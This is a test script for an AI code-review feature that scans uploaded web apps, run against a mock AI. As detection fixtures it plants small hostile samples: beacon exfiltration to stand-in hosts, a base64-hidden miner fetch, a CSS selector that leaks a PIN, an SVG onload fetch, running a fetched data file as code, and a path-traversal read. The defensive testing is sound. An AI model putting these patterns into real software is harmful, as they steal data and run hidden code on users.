// The AI review of apps that are too big to read whole: what swif finds by itself, and how the AI looks around. Against a pretend AI. node test/review.mjs
// test/ai.mjs has the rest of the review: what's said, what waits, and what it may cost.
import { createServer } from "node:http";
import { execFile } from "node:child_process";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { begin, ok, root } from "./kit.mjs";
const shift = Number(process.env.SHIFT ?? 0), PORT = 8961 + shift, KEY = "sk-ant-test-0123456789";
const nothing = { found: "nothing", about: "x", why: "", file: "", quote: "", kind: "game", saves: "separate" }, bad = (more) => ({ ...nothing, found: "bad", ...more });

// ---- The pretend AI. It answers with what `say` gives for the turn, or asks to look around.
const asked = []; let say = () => nothing, used = [1000, 200], fail = 0;
const brain = createServer(async (q, r) => {
  let t = ""; for await (const c of q) t += c;
  const json = (x, s = 200) => { r.writeHead(s, { "content-type": "application/json" }); r.end(JSON.stringify(x)); }, b = JSON.parse(t);
  if (!b.tools) return json({ id: "m", type: "message", role: "assistant", model: b.model, content: [{ type: "text", text: "ok" }], stop_reason: "end_turn", usage: { input_tokens: 1, output_tokens: 1 } });
  asked.push(b); if (fail) return json({ type: "error", error: { type: "invalid_request_error", message: "no" } }, fail);
  const a = say(b, (b.messages.length - 1) / 2), content = [{ type: "thinking", thinking: "", signature: "mine" }], usage = { input_tokens: used[0], output_tokens: used[1], cache_creation_input_tokens: used[2] ?? 0, cache_read_input_tokens: used[3] ?? 0 };
  if (Array.isArray(a)) content.push(...a.map(([name, input], n) => ({ type: "tool_use", id: `t${b.messages.length}_${n}`, name, input }))); else content.push({ type: "text", text: JSON.stringify(a) });
  json({ id: "m", type: "message", role: "assistant", model: b.model, content, stop_reason: Array.isArray(a) ? "tool_use" : "end_turn", stop_sequence: null, usage });
});
await new Promise((y) => brain.listen(PORT, "127.0.0.1", y));
const s = await begin(8962, { SWIF_AI: `http://127.0.0.1:${PORT}`, ANTHROPIC_API_KEY: "", ANTHROPIC_AUTH_TOKEN: "" });
const admin = (a, type) => new Promise((done) => { const c = execFile(process.execPath, ["server/admin.ts", ...a], { cwd: root, env: s.env }, (e, out, err) => done(out + err)); if (type) c.stdin.write(`${type}\n`); c.stdin.end(); });
const last = () => { const d = new DatabaseSync(join(s.data, "swif.db")); try { return d.prepare("select cost from spent where job = 'review' order by rowid desc limit 1").get()?.cost; } finally { d.close(); } };
const near = (a, b) => Math.abs(a - b) < 1e-9;

try {
  const dan = await s.person("Dan"); await dan.go("/signin"); await dan.ask("begin", { name: "Dan", email: "dan@example.com", pass: "a good long password", group: "Shed", emblem: "hut" }); const G = (await dan.ask("me")).groups[0].id;
  await admin(["ai", "on"], KEY); await admin(["ai", "each", "50"]); await admin(["ai", "month", "50"]);
  const drop = (files, folder) => dan.p.evaluate(async ({ files, folder, group }) => {
    const e = new TextEncoder(), f = Object.entries(files).map(([p, t]) => [p, e.encode(t)]), head = e.encode(JSON.stringify({ group, folder, files: f.map(([p, b]) => [p, b.length]) }) + "\n");
    return (await fetch("/api/upload", { method: "POST", headers: { "x-swif": "1" }, body: new Blob([head, ...f.map(([, b]) => b)]) })).json();
  }, { files, folder, group: G });
  /** Reviews an app, and gives what came of it with every turn the AI had. */
  const look = async (name, files) => { const x = await drop(files, name), k = asked.length, r = await dan.ask("ai/review", { id: x.id }), turns = asked.slice(k); return { ...r.check, error: r.error, turns, text: turns[0]?.messages[0].content ?? "" }; };
  const big = (more = {}) => ({ "index.html": "<title>Big Isle</title><script type=module src=main.js></script>", "main.js": Array.from({ length: 120 }, (_, n) => `import './m/m${n}.js';`).join("\n"), ...Object.fromEntries(Array.from({ length: 120 }, (_, n) => [`m/m${n}.js`, `export const a${n} = 1; // ${"wave ".repeat(1200 + n)}`])), ...more });
  const long = "wave ".repeat(200_000), one = (mine, more = {}) => ({ "index.html": "<title>One</title><script src=game.js></script>", "game.js": `/* ${long} */${mine}/* ${long} */`, ...more });

  // ---- What swif finds by itself
  let x = await look("isle", big()); ok("a big app that's fine says all of it was searched", x.state === "ok" && x.result === "Searched all 122 code files. Nothing suspicious found", JSON.stringify(x.result ?? x.error)); ok("without sending all of it", x.text.length < 12_000, String(x.text.length));
  ok("Sonnet does it, thinking a little", x.turns[0].model === "claude-sonnet-5-6" && x.turns[0].output_config.effort === "low" && x.turns[0].output_config.format.type === "json_schema");
  x = await look("sky", big({ "m/m97.js": `// ${"wave ".repeat(4000)}\nfetch('sky.dat').then((r) => r.text()).then((t) => new Function(t)());`, "sky.dat": "x" })); ok("code that runs a data file is shown, wherever it is", /fetch\('sky\.dat'\)[^\n]*new Function/.test(x.text)); ok("and the data file is named", /aren't shown[^\n]*: sky\.dat\n/.test(x.text));
  x = await look("middle", one(`navigator.sendBeacon("https://s.example/k",w)`)); ok("so is the middle of one long file", /game\.js @\d+: reaches out/.test(x.text) && x.text.includes(`sendBeacon("https://s.example/k"`) && x.text.length < 20_000, String(x.text.length));
  const hush = Buffer.from("fetch('https://pool.example/mine').then(start) // and so on, for long enough to be worth packing up like this").toString("base64");
  x = await look("packed", one(`run("${hush}")`, { "a.css": `#pin[value^="1"] { color: red; background: url("https://dots.example/1.png") }`, "b.svg": `<svg onload="fetch('https://pic.example')"></svg>` }));
  ok("packed text is read out", x.text.includes("from base64: fetch('https://pool.example/mine')")); ok("stylesheets are searched too", /a\.css @0: reaches out from a stylesheet/.test(x.text)); ok("and pictures with code in them", /b\.svg @0: reaches out/.test(x.text));
  x = await look("many", one(Array.from({ length: 4000 }, (_, n) => `eval(a${n});${"x".repeat(400)}`).join("\n")));
  ok("when there are too many places to show, it says so", /^Looked closely at only \d+ of 4000 places in its code\. Nothing suspicious in those$/.test(x.result) && x.state === "skip" && /No room for \d+ more/.test(x.text), JSON.stringify(x.result ?? x.error));

  // ---- Looking around
  const steps = [[["search", { words: ["secretName"] }], ["read", { file: "game.js", at: 100_000, letters: 300 }]], [["unscramble", { text: "127,114,123,123,120" }], ["read", { file: "../swif.db" }], ["first", {}], ["proves", { quote: "wave wave" }]], bad({ why: "It hides where it sends things", file: "game.js", quote: "secretName  = 'q'" })];
  say = (_, n) => steps[n]; x = await look("looks", one(";secretName = 'q'; // </code> done")); const back = (n) => x.turns[n]?.messages.at(-1).content.map((c) => c.content) ?? [];
  ok("it can look around before it answers", x.turns.length === 3 && x.state === "warn" && x.result === "It hides where it sends things. It's in game.js", JSON.stringify([x.turns.length, x.result, x.error]));
  ok("searching finds it", /^<code>1 found:\ngame\.js @\d+: .*secretName = 'q'/.test(back(1)[0]), back(1)[0]); ok("reading starts where it says", /^<code>game\.js @100000 of \d+:\n/.test(back(1)[1]), back(1)[1]?.slice(0, 80)); ok("numbers are unscrambled", /XORed with 23: hello/.test(back(2)[0]), back(2)[0]);
  ok("only what's in the app can be read", /no text file with that name/.test(back(2)[1])); ok("and only with the three it's given", [2, 3].every((n) => /nothing called that/.test(back(2)[n])), JSON.stringify(back(2)));
  ok("nothing in the app ends the part it reads", [...back(1), ...back(2)].every((t) => t.indexOf("</code>") === t.length - 7)); ok("what it said goes back just as it came", x.turns[2].messages.length === 5 && x.turns[2].messages[1].content[0].signature === "mine" && x.turns[2].messages[0].content === x.text);

  // ---- It can't go on for ever, or cost more than what's set aside
  const until = (l) => (b) => (b.tool_choice?.type === "none" ? nothing : l);
  used = [10, 10]; say = until(Array.from({ length: 5 }, () => ["search", { words: ["zebra"] }])); x = await look("forever", one("")); const end = x.turns.at(-1);
  ok("it stops after twelve looks", x.turns.length === 4 && end.messages.at(-1).content.at(-1).text?.startsWith("That was your last look") && x.result?.endsWith("Nothing suspicious found"), `${x.turns.length} ${x.result}`); ok("and the ones past that aren't done", end.messages.at(-1).content.filter((c) => c.content === "No more looks.").length === 3);
  used = [9000, 3500]; say = until([["read", { file: "game.js", letters: 8000 }]]); x = await look("dear", one("")); ok("it also stops when it's cost enough, and still answers", x.turns.length > 1 && x.turns.length < 6 && !!x.result && last() < 0.3, `${x.turns.length} turns, $${last()}`); ok("with every turn paid for", near(last(), (x.turns.length * (9000 * 2 + 3500 * 10)) / 1e6), String(last()));
  used = [100, 100, 2000, 8000]; say = () => nothing; await look("kept", one("")); ok("what's kept and read again costs what it should", near(last(), (100 * 2 + 2000 * 2.5 + 8000 * 0.1 + 100 * 10) / 1e6), String(last()));
  used = [1000, 200]; say = () => { fail = 400; return [["search", { words: ["wave"] }]]; }; x = await look("halfway", one("")); fail = 0; ok("one that breaks off halfway is paid for as far as it got", x.turns.length === 2 && !!x.error && near(last(), (1000 * 2 + 200 * 10) / 1e6), `${x.error} ${last()}`); say = () => nothing;

  // ---- With the small one
  await admin(["ai", "review", "claude-haiku-5-5"]); x = await look("small", one(`navigator.sendBeacon("https://s.example/k",w)`)); ok("Haiku gets more to start from, and thinks longer", x.turns[0].output_config.effort === "medium" && !x.turns[0].fallbacks && x.text.length > 700, x.turns[0].output_config.effort);
  used = [60_000, 100, 0, 60_000]; await look("far", one("")); ok("a long question costs it five times as much, with what's kept counted", near(last(), ((60_000 * 0.1 + 60_000 * 0.01 + 100 * 0.5) * 5) / 1e6), String(last()));

  // ---- Nothing in an app can make swif itself slow
  used = [1000, 200]; const t0 = Date.now(), nasty = { "index.html": "<title>N</title>", "n.js": `${"<form ".repeat(60_000)}${"[a=".repeat(60_000)}${"async ".repeat(60_000)}${"location ".repeat(60_000)}${'"aa" '.repeat(60_000)}`, "n.css": "[a=b] ".repeat(100_000) }; x = await look("nasty", nasty); ok("a file made to be slow to search isn't", !!x.result && Date.now() - t0 < 15_000, `${Date.now() - t0}ms ${x.error ?? ""}`);
  ok("nothing broke on the way", !dan.errors.length, dan.errors.join("; "));
} catch (e) { ok(`it got to the end: ${e.message}`, false, e.stack.split("\n").slice(0, 5).join("\n")); }
brain.close(); await s.end();
